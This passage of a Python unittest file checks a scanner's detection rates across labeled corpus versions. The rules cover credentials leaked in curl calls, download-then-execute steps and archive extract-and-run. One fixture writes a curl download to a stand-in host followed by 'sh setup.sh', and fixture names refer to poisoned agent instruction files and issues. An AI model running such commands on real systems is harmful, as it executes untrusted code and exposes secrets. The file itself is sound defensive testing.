        self.assertEqual(n39["expected_rules"], ["code.credential_in_header_or_url_candidate"])
        n41 = [entry for entry in manifest["entries"] if entry["id"] == "n41-curl-data-token"][0]
        self.assertEqual(n41["expected_rules"], ["code.credential_in_network_data_candidate"])

    def test_shipped_corpus_v9_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v9())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "9")
        self.assertEqual(result["entries_evaluated"], 97)
        # v9's labels predate G31, and one of them is the scope limit
        # G31 closes: n40 documents a token under a lowercase
        # authorization: header as a negative for both header rules, so
        # against the current rule set it is the single expected
        # mismatch — the frozen manifest is untouched; corpus v10
        # (G32) re-measures n40 with a revised label.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n40-curl-header-lowercase-authorization")
        self.assertEqual(result["mismatches"][0]["expected"], [])
        self.assertEqual(result["mismatches"][0]["actual"],
                         ["code.credential_in_header_or_url_candidate"])
        self.assertEqual(result["overall"]["true_positives"], 56)
        self.assertEqual(result["overall"]["false_positives"], 1)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 56 / 57)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Fourteen of the fifteen rules have defined per-rule rates here;
        # the G41 rule has no fixture in v9 (its rates are defined in
        # corpus v13 (G42)). The G29
        # split-download-and-execute remote-name rule's were null in v1,
        # v2, v3, v4, v5, v6, v7 and v8); the G29 rule fires on p40-p44
        # plus the revised n35 label (TP 6), the G25 rule fires on
        # p30-p34 plus n11 and n45 (TP 7), the G27 rule fires on p35-p39
        # plus the revised n29 label (TP 6), the G23 rule fires on
        # p25-p29 plus n25 and n39 (TP 7) plus the n40 mismatch (FP 1,
        # precision 7/8), the G21 rule fires on p20-p24 plus n30 and
        # n41 (TP 7), and the private-key rule fires on p01, p24 and
        # p39 (TP 3).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.credential_in_header_or_url_candidate":
                    self.assertEqual(metrics["true_positives"], 7)
                    self.assertEqual(metrics["false_positives"], 1)
                    self.assertEqual(metrics["false_negatives"], 0)
                    self.assertEqual(metrics["precision"], 7 / 8)
                    self.assertEqual(metrics["recall"], 1.0)
                    continue
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        remote = result["per_rule"]["code.split_download_and_execute_remote_name_candidate"]
        self.assertEqual(remote["true_positives"], 6)
        self.assertEqual(remote["false_positives"], 0)
        self.assertEqual(remote["false_negatives"], 0)
        split = result["per_rule"]["code.split_download_and_execute_candidate"]
        self.assertEqual(split["true_positives"], 7)
        self.assertEqual(split["false_positives"], 0)
        self.assertEqual(split["false_negatives"], 0)
        other = result["per_rule"]["code.credential_in_other_header_candidate"]
        self.assertEqual(other["true_positives"], 6)
        self.assertEqual(other["false_positives"], 0)
        self.assertEqual(other["false_negatives"], 0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 7)
        self.assertEqual(header["false_positives"], 1)
        self.assertEqual(header["false_negatives"], 0)
        self.assertEqual(header["precision"], 7 / 8)
        self.assertEqual(header["recall"], 1.0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 7)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        private = result["per_rule"]["secret.private_key_marker"]
        self.assertEqual(private["true_positives"], 3)
        self.assertEqual(private["false_positives"], 0)
        self.assertEqual(private["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged from v8: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # The n35 label is revised in v9: the fixture now fires the G29
        # rule, so its manifest entry expects that firing; n45 is a
        # cross-rule negative whose label says which rule it fires.
        manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v9" / "manifest.json").read_text(encoding="utf-8"))
        n35 = [entry for entry in manifest["entries"] if entry["id"] == "n35-curl-remote-name-form"][0]
        self.assertEqual(n35["expected_rules"], ["code.split_download_and_execute_remote_name_candidate"])
        self.assertIn("predates G29", n35["note"])
        n45 = [entry for entry in manifest["entries"] if entry["id"] == "n45-wget-explicit-output-run"][0]
        self.assertEqual(n45["expected_rules"], ["code.split_download_and_execute_candidate"])

    def test_corpus_v9_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v9", version="9")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "9")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v9_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v9 schema with v8 version": json.dumps({"schema": "bastionglass.corpus.v9", "version": "8", "entries": [good_entry]}).encode(),
            "v9 schema with v10 version": json.dumps({"schema": "bastionglass.corpus.v9", "version": "10", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v9_readme_matches_version(self):
        # The v9 README is pinned the same way the v8 one was (G28):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v9" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v9\n"))
        self.assertIn("97 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v9", readme)
        self.assertIn("fourteen rules", readme)
        self.assertNotIn("87 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v8", readme)

    def test_shipped_corpus_v10_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v10())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "10")
        self.assertEqual(result["entries_evaluated"], 107)
        # v10's labels are current: the n40 label is revised in v10, so
        # the fixture now fires the G23 rule as labeled and there are no
        # mismatches — the frozen v9 manifest is untouched.
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["overall"]["true_positives"], 64)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Fourteen of the fifteen rules have defined per-rule rates here;
        # the G41 rule has no fixture in v10 (its rates are defined in
        # corpus v13 (G42)). The G23
        # rule fires on p25-p29 plus n25, n39 and the revised n40 label
        # plus p45-p49 (TP 13), the G27 rule fires on p35-p39 plus n29
        # and n49 (TP 7), the G21 rule fires on p20-p24 plus n30 and
        # n41 (TP 7), the G29 rule fires on p40-p44 plus the revised
        # n35 label (TP 6), the G25 rule fires on p30-p34 plus n11 and
        # n45 (TP 7), and the private-key rule fires on p01, p24, p39
        # and p49 (TP 4).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 13)
        self.assertEqual(header["false_positives"], 0)
        self.assertEqual(header["false_negatives"], 0)
        other = result["per_rule"]["code.credential_in_other_header_candidate"]
        self.assertEqual(other["true_positives"], 7)
        self.assertEqual(other["false_positives"], 0)
        self.assertEqual(other["false_negatives"], 0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 7)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        remote = result["per_rule"]["code.split_download_and_execute_remote_name_candidate"]
        self.assertEqual(remote["true_positives"], 6)
        self.assertEqual(remote["false_positives"], 0)
        self.assertEqual(remote["false_negatives"], 0)
        split = result["per_rule"]["code.split_download_and_execute_candidate"]
        self.assertEqual(split["true_positives"], 7)
        self.assertEqual(split["false_positives"], 0)
        self.assertEqual(split["false_negatives"], 0)
        private = result["per_rule"]["secret.private_key_marker"]
        self.assertEqual(private["true_positives"], 4)
        self.assertEqual(private["false_positives"], 0)
        self.assertEqual(private["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged from v9: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # The n40 label is revised in v10: the fixture now fires the G23
        # rule, so its manifest entry expects that firing; n49 is a
        # cross-rule negative whose label says which rule it fires, and
        # n50/n51 are plain negatives that fire nothing.
        manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v10" / "manifest.json").read_text(encoding="utf-8"))
        n40 = [entry for entry in manifest["entries"] if entry["id"] == "n40-curl-header-lowercase-authorization"][0]
        self.assertEqual(n40["expected_rules"], ["code.credential_in_header_or_url_candidate"])
        self.assertIn("predates G31", n40["note"])
        n49 = [entry for entry in manifest["entries"] if entry["id"] == "n49-curl-header-lowercase-x-api-key"][0]
        self.assertEqual(n49["expected_rules"], ["code.credential_in_other_header_candidate"])
        n50 = [entry for entry in manifest["entries"] if entry["id"] == "n50-echo-lowercase-authorization-token"][0]
        self.assertEqual(n50["expected_rules"], [])
        n51 = [entry for entry in manifest["entries"] if entry["id"] == "n51-curl-header-lowercase-cookie-plain-value"][0]
        self.assertEqual(n51["expected_rules"], [])

    def test_corpus_v10_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v10", version="10")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "10")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v10_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v10 schema with v9 version": json.dumps({"schema": "bastionglass.corpus.v10", "version": "9", "entries": [good_entry]}).encode(),
            "v10 schema with v11 version": json.dumps({"schema": "bastionglass.corpus.v10", "version": "11", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v10_readme_matches_version(self):
        # The v10 README is pinned the same way the v9 one was (G30):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v10" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v10\n"))
        self.assertIn("107 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v10", readme)
        self.assertIn("fourteen rules", readme)
        self.assertNotIn("97 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v9", readme)

    def test_shipped_corpus_v11_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v11())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "11")
        self.assertEqual(result["entries_evaluated"], 117)
        # v11's labels are current: the ten new fixtures measure the G35
        # non-http(s) URL shape, and no frozen fixture carries one, so
        # there are no mismatches — the frozen v10 manifest is untouched.
        # No v10 label documents the G23 non-http(s) URL scope limit, so
        # unlike n25/n11/n29/n35/n40 there is no n-label to revise in
        # v11; the gap is recorded in docs/MAINTENANCE.md, not invented.
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["overall"]["true_positives"], 69)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Fourteen of the fifteen rules have defined per-rule rates here;
        # the G41 rule has no fixture in v11 (its rates are defined in
        # corpus v13 (G42)). The G23
        # rule fires on p25-p29 plus n25, n39 and the revised n40 label
        # plus p45-p49 and the new p50-p54 (TP 18), the G27 rule fires
        # on p35-p39 plus n29 and n49 (TP 7), the G21 rule fires on
        # p20-p24 plus n30 and n41 (TP 7), the G29 rule fires on p40-p44
        # plus the revised n35 label (TP 6), the G25 rule fires on
        # p30-p34 plus n11 and n45 (TP 7), and the private-key rule
        # fires on p01, p24, p39 and p49 (TP 4).
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 18)
        self.assertEqual(header["false_positives"], 0)
        self.assertEqual(header["false_negatives"], 0)
        other = result["per_rule"]["code.credential_in_other_header_candidate"]
        self.assertEqual(other["true_positives"], 7)
        self.assertEqual(other["false_positives"], 0)
        self.assertEqual(other["false_negatives"], 0)
        credential = result["per_rule"]["code.credential_in_network_data_candidate"]
        self.assertEqual(credential["true_positives"], 7)
        self.assertEqual(credential["false_positives"], 0)
        self.assertEqual(credential["false_negatives"], 0)
        remote = result["per_rule"]["code.split_download_and_execute_remote_name_candidate"]
        self.assertEqual(remote["true_positives"], 6)
        self.assertEqual(remote["false_positives"], 0)
        self.assertEqual(remote["false_negatives"], 0)
        split = result["per_rule"]["code.split_download_and_execute_candidate"]
        self.assertEqual(split["true_positives"], 7)
        self.assertEqual(split["false_positives"], 0)
        self.assertEqual(split["false_negatives"], 0)
        private = result["per_rule"]["secret.private_key_marker"]
        self.assertEqual(private["true_positives"], 4)
        self.assertEqual(private["false_positives"], 0)
        self.assertEqual(private["false_negatives"], 0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        # The x03 note is unchanged from v10: all three halves of the attack
        # now have a rule; the fixture itself still fires zero rules
        # because its token is a short placeholder below the G21 shapes.
        x03 = [gap for gap in result["known_gaps"] if gap["id"] == "x03-poisoned-setup"][0]
        self.assertIn("literal-token-in-curl-d half", x03["note"])
        self.assertIn("now have a rule", x03["note"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # The ten new labels: p50-p54 fire the G23 rule, n52-n56 fire
        # nothing; n54 documents the one-character-scheme narrowness.
        manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v11" / "manifest.json").read_text(encoding="utf-8"))
        for entry_id in ("p50-curl-ftp-query-sk", "p51-curl-file-path-github",
                         "p52-wget-dict-slack", "p53-curl-s3-aws",
                         "p54-curl-ftp-uppercase-sk"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_rules"],
                             ["code.credential_in_header_or_url_candidate"])
        for entry_id in ("n52-curl-ftp-variable", "n53-curl-file-short",
                         "n54-curl-one-char-scheme", "n55-echo-ftp-token",
                         "n56-curl-ftp-plain"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_rules"], [])
        n54 = [e for e in manifest["entries"] if e["id"] == "n54-curl-one-char-scheme"][0]
        self.assertIn("one-character", n54["note"])

    def test_corpus_v11_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v11", version="11")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "11")
        self.assertEqual(result["mismatches"], [])

    def test_corpus_v11_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v11 schema with v10 version": json.dumps({"schema": "bastionglass.corpus.v11", "version": "10", "entries": [good_entry]}).encode(),
            "v11 schema with v12 version": json.dumps({"schema": "bastionglass.corpus.v11", "version": "12", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v11_readme_matches_version(self):
        # The v11 README is pinned the same way the v10 one was (G32):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v11" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v11\n"))
        self.assertIn("117 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v11", readme)
        self.assertIn("fourteen rules", readme)
        self.assertNotIn("107 entries", readme)
        self.assertNotIn("--evaluate-corpus corpus/v10", readme)

    def test_shipped_corpus_v12_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v12())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "12")
        self.assertEqual(result["entries_evaluated"], 132)
        # v12's labels predate G56: the fifteen new entries measure the
        # G37 cross-file correlation, and the frozen v12 manifest is
        # untouched — but its n64 entry documents the G29 http(s)-only
        # scope limit that G56 closes, so it is the single expected
        # mismatch (a correlation false positive, not a rule error);
        # corpus v18 (G57) re-measures n64 with a revised label.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n64-split-ftp-remote-name")
        self.assertEqual(result["mismatches"][0]["expected"], "no_correlation")
        self.assertEqual(result["mismatches"][0]["actual"], "correlation")
        self.assertEqual(result["overall"]["true_positives"], 69)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # Fourteen of the fifteen rules have defined per-rule rates here,
        # unchanged from v11 (the G41 rule has no fixture in v12; its
        # rates are defined in corpus v13 (G42)): the multi-file entries
        # never touch the rule stats.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                if rule_id == "code.archive_extract_and_execute_candidate":
                    # No fixture exercises the G41 rule in this corpus
                    # version, so its per-rule rates are undefined
                    # here; they are defined in corpus v13 (G42).
                    self.assertIsNone(metrics["precision"])
                    self.assertIsNone(metrics["recall"])
                    continue
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        header = result["per_rule"]["code.credential_in_header_or_url_candidate"]
        self.assertEqual(header["true_positives"], 18)
        # The G37 correlation carries the n64 mismatch G56 closes:
        # seven positives correlate, seven negatives do not, one
        # false positive (n64), precision 7/8, recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 7)
        self.assertEqual(correlation["false_positives"], 1)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 7 / 8)
        self.assertEqual(correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v12 is a strict superset of frozen v11: the first 117 entries
        # and every v11 fixture file are byte-identical to v11.
        v11_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v11" / "manifest.json").read_text(encoding="utf-8"))
        v12_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v12" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v12_manifest["entries"][:117], v11_manifest["entries"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v11" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v12" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The fifteen new labels: p55-p61 correlate, n57-n64 do not.
        manifest = v12_manifest
        for entry_id in ("p55-split-explicit-download-execute",
                         "p56-split-remote-name-download-execute",
                         "p57-split-wget-sudo-execute",
                         "p58-split-two-name-pair",
                         "p59-split-reverse-manifest-order",
                         "p60-split-two-downloads-one-execution",
                         "p61-split-tmp-path"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "correlation")
            self.assertEqual(entry["expected_rules"], [])
            self.assertIn("files", entry)
            self.assertNotIn("file", entry)
        for entry_id in ("n57-split-download-inspect",
                         "n58-split-download-other-file-execution",
                         "n59-split-same-file-pair",
                         "n60-split-download-remove",
                         "n61-split-download-comment",
                         "n62-split-download-sh-c-execution",
                         "n63-split-case-mismatch",
                         "n64-split-ftp-remote-name"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_outcome"], "no_correlation")
            self.assertEqual(entry["expected_rules"], [])
        n59 = [e for e in manifest["entries"] if e["id"] == "n59-split-same-file-pair"][0]
        self.assertIn("G25", n59["note"])
        n64 = [e for e in manifest["entries"] if e["id"] == "n64-split-ftp-remote-name"][0]
        self.assertIn("http(s)-only", n64["note"])

    def test_corpus_v12_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
            {"safe.py": "print('synthetic')\n"},
            schema="bastionglass.corpus.v12", version="12")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "12")
        self.assertEqual(result["mismatches"], [])
        self.assertNotIn("correlation", result)
        # A multi-file entry is accepted in a v12 manifest.
        path = self.write_corpus(
            [self.multifile_entry("pair", ["a.sh", "b.sh"], "positive", "correlation")],
            {"a.sh": "curl -o setup.sh https://example.invalid/setup.sh\n",
             "b.sh": "sh setup.sh\n"},
            schema="bastionglass.corpus.v12", version="12")
        result = bg.evaluate_corpus(path)
        self.assertEqual(result["corpus_version"], "12")
        self.assertEqual(result["mismatches"], [])
        self.assertEqual(result["correlation"]["true_positives"], 1)
        self.assertEqual(result["correlation"]["precision"], 1.0)
        self.assertEqual(result["correlation"]["recall"], 1.0)

    def test_corpus_v12_schema_version_mismatch_rejected(self):
        good_entry = self.entry("ok", "safe.py", "negative", [], "rules")
        cases = {
            "v12 schema with v11 version": json.dumps({"schema": "bastionglass.corpus.v12", "version": "11", "entries": [good_entry]}).encode(),
            "v12 schema with v13 version": json.dumps({"schema": "bastionglass.corpus.v12", "version": "13", "entries": [good_entry]}).encode(),
            "v21 schema": json.dumps({"schema": "bastionglass.corpus.v21", "version": "21", "entries": [good_entry]}).encode(),
        }
        for label, raw in cases.items():
            with self.subTest(label=label):
                path = self.write_corpus([], {"safe.py": "print('synthetic')\n"}, raw_manifest=raw)
                with self.assertRaisesRegex(bg.BoundaryError, "invalid_corpus"):
                    bg.evaluate_corpus(path)

    def test_corpus_v12_readme_matches_version(self):
        # The v12 README is pinned the same way the v11 one was (G36):
        # heading, entry count, command and rule count must match the
        # version, so a stale copy cannot repeat the v7 README error.
        readme = (Path(bg.__file__).parent / "corpus" / "v12" / "README.md").read_text(encoding="utf-8")
        self.assertTrue(readme.startswith("# Labeled evaluation corpus v12\n"))
        self.assertIn("132 entries", readme)
        self.assertIn("--evaluate-corpus corpus/v12", readme)
        self.assertIn("fourteen rules", readme)
        self.assertIn("correlation", readme)
        self.assertNotIn("117 entries", readme)

    def shipped_corpus_v13(self):
        return str(Path(bg.__file__).parent / "corpus" / "v13")

    def test_shipped_corpus_v13_evaluates_clean(self):
        result = bg.evaluate_corpus(self.shipped_corpus_v13())
        self.assertEqual(result["schema"], "bastionglass.corpus-evaluation.v1")
        self.assertEqual(result["corpus_version"], "13")
        self.assertEqual(result["entries_evaluated"], 142)
        # v13's labels are current for the ten new G41 entries, and no
        # frozen fixture carries a tar/unzip command — but the frozen
        # v12 entries it inherits include n64, which documents the G29
        # http(s)-only scope limit that G56 closes, so it is the single
        # expected mismatch; the frozen v12 manifest is untouched.
        self.assertEqual(len(result["mismatches"]), 1)
        self.assertEqual(result["mismatches"][0]["id"], "n64-split-ftp-remote-name")
        self.assertEqual(result["mismatches"][0]["expected"], "no_correlation")
        self.assertEqual(result["mismatches"][0]["actual"], "correlation")
        self.assertEqual(result["overall"]["true_positives"], 74)
        self.assertEqual(result["overall"]["false_positives"], 0)
        self.assertEqual(result["overall"]["false_negatives"], 0)
        self.assertEqual(result["overall"]["precision"], 1.0)
        self.assertEqual(result["overall"]["recall"], 1.0)
        # All fifteen rules now have defined per-rule rates here: the
        # G41 rule is defined in v13 (TP 5) instead of null as in v12.
        for rule_id, metrics in result["per_rule"].items():
            with self.subTest(rule=rule_id):
                self.assertEqual(metrics["precision"], 1.0)
                self.assertEqual(metrics["recall"], 1.0)
        archive = result["per_rule"]["code.archive_extract_and_execute_candidate"]
        self.assertEqual(archive["true_positives"], 5)
        # The G37 correlation carries the n64 mismatch G56 closes:
        # seven positives correlate, seven negatives do not, one
        # false positive (n64), precision 7/8, recall 1.0.
        correlation = result["correlation"]
        self.assertEqual(correlation["true_positives"], 7)
        self.assertEqual(correlation["false_positives"], 1)
        self.assertEqual(correlation["false_negatives"], 0)
        self.assertEqual(correlation["true_negatives"], 7)
        self.assertEqual(correlation["precision"], 7 / 8)
        self.assertEqual(correlation["recall"], 1.0)
        self.assertEqual([gap["id"] for gap in result["known_gaps"]],
                         ["x01-poisoned-agents-md", "x02-poisoned-issue", "x03-poisoned-setup"])
        self.assertIn("not production efficacy", result["corpus_limits"])
        self.assertEqual(result["security_verdict"], "not_provided")
        self.assertNotIn("X" * 32, json.dumps(result))
        # v13 is a strict superset of frozen v12: the first 132 entries
        # and every v12 fixture file are byte-identical to v12.
        v12_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v12" / "manifest.json").read_text(encoding="utf-8"))
        v13_manifest = json.loads((Path(bg.__file__).parent / "corpus" / "v13" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(v13_manifest["entries"][:132], v12_manifest["entries"])
        for fixture in (Path(bg.__file__).parent / "corpus" / "v12" / "fixtures").iterdir():
            self.assertEqual(
                (Path(bg.__file__).parent / "corpus" / "v13" / "fixtures" / fixture.name).read_bytes(),
                fixture.read_bytes(), fixture.name)
        # The ten new labels: p62-p66 fire the archive rule, n65-n69
        # fire nothing.
        manifest = v13_manifest
        for entry_id in ("p62-archive-tar-shell-execution",
                         "p63-archive-unzip-direct-execution",
                         "p64-archive-tar-explicit-directory",
                         "p65-archive-chmod-then-execute",
                         "p66-archive-same-line-execution"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_rules"], ["code.archive_extract_and_execute_candidate"])
            self.assertEqual(entry["expected_outcome"], "rules")
        for entry_id in ("n65-archive-list-only",
                         "n66-archive-extract-only",
                         "n67-archive-execute-outside-tree",
                         "n68-archive-sh-c-execution",
                         "n69-archive-unzip-list"):
            entry = [e for e in manifest["entries"] if e["id"] == entry_id][0]
            self.assertEqual(entry["expected_rules"], [])
            self.assertEqual(entry["expected_outcome"], "rules")
        n68 = [e for e in manifest["entries"] if e["id"] == "n68-archive-sh-c-execution"][0]
        self.assertIn("sh -c", n68["note"])
        n64 = [e for e in manifest["entries"] if e["id"] == "n64-split-ftp-remote-name"][0]
        self.assertIn("http(s)-only", n64["note"])

    def test_corpus_v13_schema_accepted(self):
        path = self.write_corpus(
            [self.entry("ok", "safe.py", "negative", [], "rules")],
